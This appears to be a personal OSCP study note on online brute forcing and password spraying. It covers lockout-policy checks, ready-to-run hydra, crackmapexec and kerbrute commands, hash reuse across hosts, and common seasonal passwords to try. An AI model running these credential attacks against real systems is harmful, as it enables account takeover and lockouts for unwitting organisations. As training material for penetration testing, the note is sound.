---
tags: [password, tool]
---
# Online Brute Force & Password Spraying

> Guessing credentials against a *live* service. Slow, noisy, and lockout-prone — use it surgically, not blindly.
> Related: [[Password Attacks MOC]] · [[Authentication Attacks]] · [[AD MOC]]

## Brute force vs spraying (the crucial distinction)
- **Brute force** — many passwords against **one** user. Risks locking that account fast.
- **Password spraying** — **one** (or a few) common passwords against **many** users. Stays under lockout
  thresholds. In AD, spraying is the default; brute force is a last resort.

```
BRUTE:   user  ×  [pass1, pass2, pass3, ...]      → locks the account
SPRAY:   [user1, user2, user3, ...]  ×  pass1     → one attempt each, safe-ish
```

## ALWAYS check the lockout policy first (exam-critical)
```bash
crackmapexec smb <dc> -u user -p pass --pass-pol
rpcclient -U "" -N <dc> -c getdompwinfo
```
If lockout threshold is 5, never send a 6th attempt to any account. Locking out the domain on the exam is a
self-inflicted disaster. → [[AD MOC]]

## The tools by service
```bash
# hydra — general-purpose network login brute
hydra -l admin -P rockyou.txt ssh://$IP -t 4
hydra -L users.txt -P pass.txt ftp://$IP
hydra -L users.txt -p 'Spring2024!' $IP http-post-form \
  "/login:user=^USER^&pass=^PASS^:Invalid"          # web login (get params from Burp) → [[Authentication Attacks]]

# crackmapexec / netexec — the AD sprayer (SMB/WinRM/LDAP/MSSQL/RDP)
crackmapexec smb <dc> -u users.txt -p 'Welcome1' --continue-on-success
crackmapexec winrm <host> -u users.txt -p pass.txt
crackmapexec smb <subnet> -u user -H <hash> --local-auth       # local-admin hash reuse across hosts

# kerbrute — fast AD user-enum + spray via Kerberos pre-auth (no Windows event 4625, low lockout noise)
kerbrute userenum -d corp.htb --dc <dc> users.txt
kerbrute passwordspray -d corp.htb --dc <dc> users.txt 'Spring2024!'
```

## Choosing what to try (don't spray rockyou blindly)
Online attacks must be **targeted** or they're a time sink:
- **Found/reused creds** first (from configs, other services). → [[Password Attacks MOC]]
- **Default creds** for the specific product. → [[Service Enumeration Methodology]]
- **Seasonal/company patterns**: `Spring2024!`, `Winter2024`, `<Company>123!`, `Welcome1`, `Password1`.
- **cewl** wordlist scraped from the target site + mutation rules. → [[Wordlists]]
- Usernames enumerated via SMTP/LDAP/kerbrute/RID cycling. → [[25 - SMTP]] · [[389 - LDAP]]

## When online brute is actually appropriate
- A service with **no lockout** (many web apps, FTP, SSH configs) *and* a strong reason to expect a weak/known
  password (a hint, a default, a reused pattern).
- A **single common password** sprayed across a validated user list (low risk).

## Pitfalls  #rabbit-hole
- **The #1 OSCP time sink:** blind rockyou brute against a login when the real path is a credential in a config
  file or a default password. Enumerate and reuse first.
- Wrong failure string in hydra/ffuf → false positives (everything looks valid). Verify hits manually.
- Spraying without the lockout policy → locked accounts (exam-fatal in AD).
- Rate limiting / fail2ban silently drops you — slow the thread count (`-t 4`) or you'll get IP-banned.
